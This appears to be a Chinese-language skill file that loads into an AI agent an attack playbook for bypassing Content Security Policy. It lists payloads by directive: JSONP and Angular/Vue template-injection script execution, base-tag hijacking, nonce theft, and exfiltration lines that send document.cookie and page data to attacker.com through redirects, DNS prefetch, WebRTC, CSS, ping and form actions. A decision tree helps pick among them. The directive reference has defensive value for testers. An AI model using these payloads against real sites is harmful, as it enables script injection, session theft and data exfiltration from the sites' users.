---
name: csp-bypass-advanced
description: >-
  高级内容安全策略（CSP）绕过技术。当 XSS 或数据外带被 CSP 阻止，需要寻找策略弱点、可信端点滥用、nonce 泄露或 CSP 无法阻止的外带通道时使用。
---

# SKILL: CSP 绕过 — 高级技术

> **AI LOAD INSTRUCTION**: 涵盖按指令分类的绕过技术、nonce/hash 滥用、可信 CDN 利用、绕过 CSP 的数据外带以及框架特有的绕过方式。基础模型常常在不检查 CSP 是否实际使用 `unsafe-inline` 的情况下就建议绕过它，或者忽略关键的 `base-uri` 和 `object-src` 缺口。

## 0. 相关路由

- [xss-cross-site-scripting](../xss-cross-site-scripting/SKILL.md) 获取在 CSP 绕过之后投递的 XSS 向量
- [dangling-markup-injection](../dangling-markup-injection/SKILL.md) 当 CSP 阻止脚本但存在 HTML 注入时 — 在无 JS 条件下外带数据
- [crlf-injection](../crlf-injection/SKILL.md) 当 CRLF 可注入 CSP 响应头或通过响应拆分窃取 nonce 时
- [waf-bypass-techniques](../waf-bypass-techniques/SKILL.md) 当需要同时绕过 WAF 与 CSP 时
- [clickjacking](../clickjacking/SKILL.md) 当 CSP 缺少 `frame-ancestors` 时 — 仍可能存在点击劫持

---

## 1. CSP 指令参考矩阵

| 指令 | 控制内容 | 默认回退 |
|---|---|---|
| `default-src` | 所有未显式设置的 `-src` 指令的回退项 | 无（浏览器默认：全部允许） |
| `script-src` | JavaScript 执行 | `default-src` |
| `style-src` | CSS 加载 | `default-src` |
| `img-src` | 图片加载 | `default-src` |
| `connect-src` | XHR、fetch、WebSocket、EventSource | `default-src` |
| `frame-src` | iframe/frame 来源 | `default-src` |
| `font-src` | 字体加载 | `default-src` |
| `object-src` | `<object>`、`<embed>`、`<applet>` | `default-src` |
| `media-src` | `<audio>`、`<video>` | `default-src` |
| `base-uri` | `<base>` 元素 | **无回退** — 未设置则不受限 |
| `form-action` | 表单提交目标 | **无回退** — 未设置则不受限 |
| `frame-ancestors` | 谁可以嵌入本页面（替代 X-Frame-Options） | **无回退** — 未设置则不受限 |
| `report-uri` / `report-to` | 违规报告发送位置 | N/A |
| `navigate-to` | 导航目标（浏览器支持有限） | **无回退** |

**关键洞察**：`base-uri`、`form-action` 和 `frame-ancestors` 不会回退到 `default-src`。它们的缺失总是一个潜在的绕过向量。

---

## 2. 按指令分类的绕过技术

### 2.1 `script-src 'self'`

应用仅允许加载自身 Origin 的脚本。绕过向量：

| 向量 | 技术 |
|---|---|
| JSONP 端点 | `<script src="/api/jsonp?callback=alert(1)//"></script>` — JSONP 将 callback 反射为 JS |
| 上传的 JS 文件 | 上传 `.js` 文件（例如头像上传接受任意扩展名）→ `<script src="/uploads/evil.js"></script>` |
| DOM XSS sink | 找到现有同源 JS 中的 DOM sink（innerHTML、eval、document.write）— 通过 URL fragment/参数注入 |
| Angular/Vue 模板注入 | 如果框架从 `'self'` 加载，注入模板表达式：`{{constructor.constructor('alert(1)')()}}` |
| Service Worker | 从同源注册 SW → 拦截并修改响应 |
| 路径混淆 | `<script src="/user-content/;/legit.js">` — 服务器因路径解析返回用户内容，但 URL 匹配 `'self'` |

### 2.2 带 CDN 白名单的 `script-src`

```
script-src 'self' *.googleapis.com *.gstatic.com cdn.jsdelivr.net
```

| 白名单 CDN | 绕过 |
|---|---|
| `cdnjs.cloudflare.com` | 通过 CDNJS 托管任意 JS（寻找带 callback/eval 的库）：`angular.js` → 模板注入 |
| `cdn.jsdelivr.net` | jsdelivr 提供任意 npm 包或 GitHub 文件：`cdn.jsdelivr.net/npm/attacker-package@1.0.0/evil.js` |
| `*.googleapis.com` | Google JSONP 端点、Google Maps callback 参数 |
| `unpkg.com` | 与 jsdelivr 相同 — 提供任意 npm 包 |
| `*.cloudfront.net` | CloudFront 分发是共享的 — 任意 CF 客户的 JS 都被允许 |

**技巧**：在白名单域名中搜索 JSONP 端点：`site:googleapis.com inurl:callback`

### 2.3 `script-src 'unsafe-eval'`

`eval()`、`Function()`、`setTimeout(string)`、`setInterval(string)` 全都被允许。

```javascript
// Template injection → RCE-equivalent in browser
[].constructor.constructor('alert(document.cookie)')()

// JSON.parse doesn't execute code, but if result is used in eval context:
// App does: eval('var x = ' + JSON.parse(userInput))
```

### 2.4 `script-src 'nonce-xxx'`

只有带匹配 nonce 属性的脚本才会执行。

| 绕过 | 条件 |
|---|---|
| Nonce 复用 | 服务器跨请求或对所有用户使用同一 nonce → 可预测 |
| 通过 CRLF 注入 nonce | 响应头中的 CRLF → 注入带已知 nonce 的新 CSP 头，或注入 `<script nonce="known">` |
| 利用悬空标记窃取 nonce | `<img src="https://attacker.com/steal?`（未闭合）→ 包含 nonce 的页面内容作为 URL 参数泄露 |
| DOM clobbering | 通过 DOM clobbering 覆盖 nonce 校验代码：`<form id="nonce"><input id="nonce" value="attacker-controlled">` |
| Script gadget | 受信任的 nonced 脚本使用 DOM 数据创建新的 script 元素 — 注入该 DOM 数据 |

### 2.5 `script-src 'strict-dynamic'`

信任传播：任何由已受信任脚本创建的脚本也被信任，与来源无关。

| 绕过 | 技术 |
|---|---|
| `base-uri` 注入 | `<base href="https://attacker.com/">` → 相对脚本 `src` 解析到攻击者域名。受信任的父脚本加载 `./lib.js`，现在指向 `https://attacker.com/lib.js` |
| 受信任代码中的 script gadget | 寻找执行 `document.createElement('script'); s.src = location.hash.slice(1)` 的受信任脚本 → 通过 URL fragment 控制 |
| 受信任脚本中的 DOM XSS | 受信任脚本从用户可控来源读取 `innerHTML` → 注入的 `<script>` 通过 `strict-dynamic` 获得信任 |

### 2.6 Angular / Vue CSP 绕过

**Angular（启用 CSP 时）：**
```html
<!-- Angular template expression bypasses script-src when angular.js is whitelisted -->
<div ng-app ng-csp>
  {{$eval.constructor('alert(1)')()}}
</div>

<!-- Angular >= 1.6 sandbox removed, so simpler: -->
{{constructor.constructor('alert(1)')()}}
```

**Vue.js：**
```html
<!-- Vue 2 with runtime compiler -->
<div id=app>{{_c.constructor('alert(1)')()}}</div>
<script src="https://whitelisted-cdn/vue.js"></script>
<script>new Vue({el:'#app'})</script>
```

### 2.7 缺少 `object-src`

如果未设置 `object-src`（回退到 `default-src`），且 `default-src` 允许某些 Origin：

```html
<!-- Flash-based bypass (legacy, mostly patched, but still appears on old systems) -->
<object data="https://attacker.com/evil.swf" type="application/x-shockwave-flash">
  <param name="AllowScriptAccess" value="always">
</object>

<!-- PDF plugin abuse -->
<embed src="/user-upload/evil.pdf" type="application/pdf">
```

### 2.8 缺少 `base-uri`

```html
<!-- Inject base tag → all relative URLs resolve to attacker -->
<base href="https://attacker.com/">

<!-- Existing script: <script src="/js/app.js"> -->
<!-- Now loads: https://attacker.com/js/app.js -->
```

这会针对相对脚本路径绕过 `'nonce-xxx'`、`'strict-dynamic'` 和 `script-src 'self'`。

### 2.9 缺少 `frame-ancestors`

有 CSP 但没有 `frame-ancestors` → 页面可被嵌入框架 → 可能实施点击劫持。

如果存在 CSP，`X-Frame-Options` 响应头会被 `frame-ancestors` 覆盖。但如果 CSP 存在却缺少 `frame-ancestors`，某些浏览器会完全忽略 XFO。

---

## 3. META 标签中的 CSP 与响应头中的 CSP

```html
<meta http-equiv="Content-Security-Policy" content="script-src 'self'">
```

**Meta 标签的限制：**
- 无法设置 `frame-ancestors`（在 meta 中被忽略）
- 无法设置 `report-uri` / `report-to`
- 无法设置 `sandbox`
- 如果通过 HTML 注入在 DOM 顺序上位于 meta 标签 *之前*，攻击者的 meta CSP 可能先被处理（浏览器使用最先遇到的）
- 如果页面同时有响应头 CSP 和 meta CSP，**两者都会生效**（取最严格的）

---

## 4. 绕过 CSP 进行数据外带

当 `connect-src`、`img-src` 等被锁定时，可用的替代外带通道：

| 通道 | 阻止它所需的 CSP 指令 | 技术 |
|---|---|---|
| DNS prefetch | 无（CSP 无法阻止 DNS） | `<link rel="dns-prefetch" href="//data.attacker.com">` |
| WebRTC | 无（CSP 无法阻止） | `new RTCPeerConnection({iceServers:[{urls:'stun:attacker.com'}]})` |
| `<link rel=prefetch>` | `default-src` 或 `connect-src` | CSP 中常被遗漏 |
| 基于重定向 | `navigate-to`（很少设置） | `location='https://attacker.com/?'+document.cookie` |
| CSS 注入 | `style-src` | `<style>body{background:url(https://attacker.com/?data)}</style>` |
| `<a ping>` | `connect-src` | `<a ping="https://attacker.com/collect" href="#">click</a>` |
| `report-uri` 泄露 | N/A | 触发 CSP 违规 → 报告中包含带数据的 blocked-uri |
| 表单提交 | `form-action` | `<form action="https://attacker.com/"><button>Submit</button></form>` |

**基于 DNS 的外带几乎无法用 CSP 阻止** — 这是最可靠的通道。

---

## 5. CSP 绕过决策树

```
CSP present?
├── Read full policy (response headers + meta tags)
│
├── Check for obvious weaknesses
│   ├── 'unsafe-inline' in script-src? → Standard XSS works
│   ├── 'unsafe-eval' in script-src? → eval/Function/setTimeout bypass
│   ├── * or data: in script-src? → <script src="data:,alert(1)">
│   └── No CSP header at all on some pages? → Find CSP-free page
│
├── Check missing directives
│   ├── No base-uri? → <base href="https://attacker.com/"> → hijack relative scripts
│   ├── No object-src? → Flash/plugin-based bypass (legacy)
│   ├── No form-action? → Exfil via form submission
│   ├── No frame-ancestors? → Clickjacking possible
│   └── No connect-src falling back to lax default-src? → fetch/XHR exfil
│
├── script-src 'self'?
│   ├── Find JSONP endpoints on same origin
│   ├── Find file upload → upload .js file
│   ├── Find DOM XSS in existing same-origin scripts
│   └── Find Angular/Vue loaded from self → template injection
│
├── script-src with CDN whitelist?
│   ├── Check CDN for JSONP endpoints
│   ├── Check jsdelivr/unpkg/cdnjs → load attacker-controlled package
│   └── Check *.cloudfront.net → shared distribution namespace
│
├── script-src 'nonce-xxx'?
│   ├── Nonce reused across requests? → Replay
│   ├── CRLF injection available? → Inject nonce
│   ├── Dangling markup to steal nonce
│   └── Script gadget in trusted scripts
│
├── script-src 'strict-dynamic'?
│   ├── base-uri not set? → <base> hijack
│   ├── DOM XSS in trusted script? → Inherit trust
│   └── Script gadget creating dynamic scripts from DOM data
│
└── All script execution blocked?
    ├── Dangling markup injection → exfil without JS (see ../dangling-markup-injection/SKILL.md)
    ├── DNS prefetch exfiltration
    ├── WebRTC exfiltration
    ├── CSS injection for data extraction
    └── Form action exfiltration
```

---

## 6. 技巧笔记 — AI 模型遗漏的要点

1. **`default-src 'self'` 不会限制 `base-uri` 或 `form-action`** — 它们没有回退项。这是 CSP 的第一大常见错误。
2. **`strict-dynamic` 忽略白名单**：当存在 `strict-dynamic` 时，基于主机的允许列表和 `'self'` 在脚本加载时都会被忽略。只有 nonce/hash 和信任传播才起作用。
3. **多个 CSP 会叠加**：如果同时存在 `Content-Security-Policy` 响应头和 `<meta>` CSP，浏览器会同时执行两者 — 实际策略是二者的交集（最严格的）。
4. **`Content-Security-Policy-Report-Only`** 不会强制执行 — 它只上报。检查响应头名称是否正确。
5. **Nonce 长度很重要**：Nonce 应有至少 128 位的熵。过短或可预测的 nonce 可以被暴力破解或猜出。
6. **Report-uri 信息泄露**：发送到 `report-uri` 的 CSP 违规报告包含 `blocked-uri`、`source-file`、`line-number` — 这会将内部 URL、脚本路径和页面结构泄露给控制报告端点的人。
7. **script-src 中的 `data:`**：`script-src 'self' data:` 允许 `<script src="data:text/javascript,alert(1)">` — 这是简单的绕过，但在真实世界的 CSP 中很常见。
